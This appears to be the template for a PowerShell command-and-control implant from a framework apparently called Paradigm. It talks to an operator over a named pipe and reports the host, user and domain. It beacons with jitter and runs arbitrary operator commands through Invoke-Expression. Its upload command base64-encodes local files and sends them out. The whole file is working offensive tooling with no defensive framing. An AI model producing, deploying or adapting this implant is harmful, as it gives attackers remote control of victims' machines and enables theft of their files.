    $pipeHost  = "__PARADIGM_PIPE_HOST__"
    $pipeName  = "__PARADIGM_PIPE_NAME__"
    $sleepTime = 2
    $failCount = 0
    $maxFails  = 5

    $pipeStream = $null
    $reader     = $null
    $writer     = $null
    $agentId    = $null

    function Connect-Pipe {
        $pipe = New-Object System.IO.Pipes.NamedPipeClientStream(
            $pipeHost, $pipeName,
            [System.IO.Pipes.PipeDirection]::InOut
        )
        $pipe.Connect(10000)
        $script:reader     = New-Object System.IO.BinaryReader($pipe)
        $script:writer     = New-Object System.IO.BinaryWriter($pipe)
        $script:pipeStream = $pipe
    }

    function Send-Message($msg) {
        $json  = $msg | ConvertTo-Json -Compress
        $bytes = [System.Text.Encoding]::UTF8.GetBytes($json)
        $len   = $bytes.Length
        $lenBytes = [System.BitConverter]::GetBytes([System.Net.IPAddress]::HostToNetworkOrder($len))
        $writer.Write($lenBytes)
        $writer.Write($bytes)
        $writer.Flush()
    }

    function Receive-Message {
        $lenBytes = $reader.ReadBytes(4)
        if ($lenBytes.Length -lt 4) { throw "pipe closed" }
        $len  = [System.Net.IPAddress]::NetworkToHostOrder([System.BitConverter]::ToInt32($lenBytes, 0))
        $data = $reader.ReadBytes($len)
        return [System.Text.Encoding]::UTF8.GetString($data) | ConvertFrom-Json
    }

    function Send-Receive($msg) {
        Send-Message $msg
        return Receive-Message
    }

    function Invoke-UploadFile($filePath) {
        $bytes    = [System.IO.File]::ReadAllBytes($filePath)
        $b64      = [Convert]::ToBase64String($bytes)
        $baseName = (Get-Item $filePath).Name
        $resp = Send-Receive @{
            action   = "upload"
            filename = $baseName
            content  = $b64
        }
        return $resp
    }

    function Post-Result($id, $ok, $result) {
        $cwd = (Get-Location).Path
        $resp = Send-Receive @{
            action = "outwards"
            id     = $id
            ok     = [bool]$ok
            result = $result
            cwd    = $cwd
        }
        return $resp
    }

    function Register-Agent {
        $arch = if ([Environment]::Is64BitProcess) { "x64" } else { "x86" }
        $proc = (Get-Process -Id $PID).ProcessName

        try {
            $resp = Send-Receive @{
                action   = "register"
                hostname = $env:COMPUTERNAME
                username = $env:USERNAME
                domain   = $env:USERDOMAIN
                pid      = $PID
                arch     = $arch
                proc     = $proc
                sleep    = $sleepTime
            }
            $script:agentId = $resp.id
            Write-Host "Registered agent with id $agentId"
        }
        catch {
            Write-Warning "Failed to register: $($_.Exception.Message)"
            $script:agentId = $null
        }
    }

    function Check-In {
        $cwd  = (Get-Location).Path
        $arch = if ([Environment]::Is64BitProcess) { "x64" } else { "x86" }
        $proc = (Get-Process -Id $PID).ProcessName

        try {
            Send-Receive @{
                action   = "checkin"
                id       = $agentId
                hostname = $env:COMPUTERNAME
                username = $env:USERNAME
                domain   = $env:USERDOMAIN
                pid      = $PID
                cwd      = $cwd
                arch     = $arch
                proc     = $proc
                sleep    = $sleepTime
            } | Out-Null
        }
        catch {
            Write-Warning "Check-in failed: $($_.Exception.Message)"
        }
    }

    # --- main ---
    # Outer loop: reconnects pipe on failure
    while ($true) {
        try {
            Connect-Pipe

            # Retry registration until success
            while (-not $agentId) {
                Register-Agent
                if (-not $agentId) {
                    Start-Sleep -Seconds $sleepTime
                    # Reconnect pipe for next attempt
                    if ($pipeStream) { $pipeStream.Close() }
                    Connect-Pipe
                }
            }

            # Poll loop
            while ($true) {
                # Heartbeat
                Check-In

                # Poll for work
                $resp = Send-Receive @{ action = "inwards"; id = $agentId }
                $failCount = 0

                if ($resp.status -eq "no_work") {
                    # Add jitter: ±20%
                    $jitter = $sleepTime * 0.2
                    $actual = $sleepTime + (Get-Random -Minimum (-$jitter) -Maximum $jitter)
                    if ($actual -lt 0.1) { $actual = 0.1 }
                    Start-Sleep -Seconds $actual
                    continue
                }

                if ($resp.action -eq "re-register") {
                    Write-Host "Server requested re-registration..."
                    $script:agentId = $null
                    Register-Agent
                    Start-Sleep -Seconds $sleepTime
                    continue
                }

                $job = $resp
                $id  = $job.id
                $op  = $job.op

                Write-Host "Received job $id ($op)"

                $ok = $true
                $result = ""

                # Built-in: change sleep interval
                if ($op -match '^__sleep__\s+([\d.]+)$') {
                    $sleepTime = [double]$Matches[1]
                    $result = "Sleep interval set to $sleepTime seconds"
                    $ok = $true
                }
                elseif ($op -eq '__kill__') {
                    $result = "Agent terminated"
                    $ok = $true
                    try { Post-Result -id $id -ok $ok -result $result } catch {}
                    # Close pipe and exit
                    if ($pipeStream) { $pipeStream.Close() }
                    return
                }
                elseif ($op -match '^__upload__\s+(.+)$') {
                    $uploadPath = $Matches[1].Trim("'`"")
                    try {
                        Invoke-UploadFile $uploadPath
                        $result = "Uploaded: $uploadPath"
                        $ok = $true
                    }
                    catch {
                        $ok = $false
                        $result = $_.Exception.Message
                    }
                }
                else {
                    try {
                        $result = Invoke-Expression $op 2>&1 | Out-String -Width 4096
                        $ok = $true
                    }
                    catch {
                        $ok = $false
                        $result = $_.Exception.Message
                    }
                }

                try {
                    Post-Result -id $id -ok $ok -result $result
                    $failCount = 0
                }
                catch {
                    $failCount++
                    Write-Warning "Failed to post result ($failCount/$maxFails): $($_.Exception.Message)"
                    if ($failCount -ge $maxFails) { break }
                }
            }
        }
        catch {
            $failCount++
            Write-Warning "Pipe connection failed ($failCount/$maxFails): $($_.Exception.Message)"
            if ($failCount -ge $maxFails) {
                Write-Host "Pipe unreachable $maxFails times in a row. Exiting."
                break
            }
            Start-Sleep -Seconds 2
        }
        finally {
            if ($pipeStream) {
                try { $pipeStream.Close() } catch {}
                $script:pipeStream = $null
                $script:reader     = $null
                $script:writer     = $null
            }
        }
    }
